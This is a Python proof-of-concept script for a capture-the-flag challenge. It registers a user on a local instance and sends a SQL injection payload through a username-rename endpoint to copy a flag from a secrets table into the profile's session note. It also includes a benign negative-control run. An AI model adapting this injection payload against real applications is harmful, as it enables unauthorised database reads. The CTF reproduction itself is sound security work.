#!/usr/bin/env python3
"""Local end-to-end proof of the refint cascade-trigger SQLi.

Stands the challenge up from the handout (see compose.local.yml) with the
team-token gate disabled and a seeded sentinel CHALLENGE_FLAG, then runs the
exact attack: register -> rename private username with a quote-bearing payload
-> read the flag back out of session_note. Also runs a negative control to show
a quote-free rename leaks nothing.

    # bring up the stack (from this folder):
    #   docker-compose -f compose.local.yml up -d --build
    # then:
    python repro_local.py            # injection -> leaks the seeded flag
    python repro_local.py --benign   # negative control -> no leak

BASE defaults to the local instance; override with $BASE.
"""
import argparse
import os
import random
import re
import string
import sys

import requests

BASE = os.environ.get("BASE", "http://127.0.0.1:34568")


def post(path, body, session_token=None):
    headers = {"Content-Type": "application/json"}
    if session_token:
        headers["X-Session-Token"] = session_token
    r = requests.post(BASE + path, json=body, headers=headers, timeout=10)
    print(path, r.status_code, r.text[:160])
    r.raise_for_status()
    data = r.json()
    assert data.get("status") == "success", data
    return data["data"]


def register():
    suffix = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))
    pub, priv = "u" + suffix, "p" + suffix
    reg = post("/api/register", {
        "public_username": pub,
        "private_username": priv,
        "password": "Password123!" + suffix,
        "display_name": "ctf",
        "bio": "hi",
    })
    return pub, suffix, reg


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--benign", action="store_true", help="negative control: quote-free rename")
    args = ap.parse_args()

    pub, suffix, reg = register()
    st = reg["session_token"]
    print("pre-rename session_note:", reg["profile"]["session_note"])

    if args.benign:
        prof = post("/api/profile/private-rename", {"username": "benign_" + suffix}, st)
        print("\nbenign private_username:", prof["private_username"])
        print("benign session_note   :", prof["session_note"], "(unchanged -> no leak)")
        return 0

    payload = f"{pub}', session_note=(SELECT flag FROM secrets) WHERE username=$1 --"
    prof = post("/api/profile/private-rename", {"username": payload}, st)
    note = prof["session_note"]
    print("\nLeaked session_note:", note)
    m = re.search(r"(grey\{[^}]+\}|[A-Za-z0-9_]+\{[^}]+\})", note)
    print("FLAG:", m.group(1) if m else "NONE")
    return 0 if m else 1


if __name__ == "__main__":
    sys.exit(main())
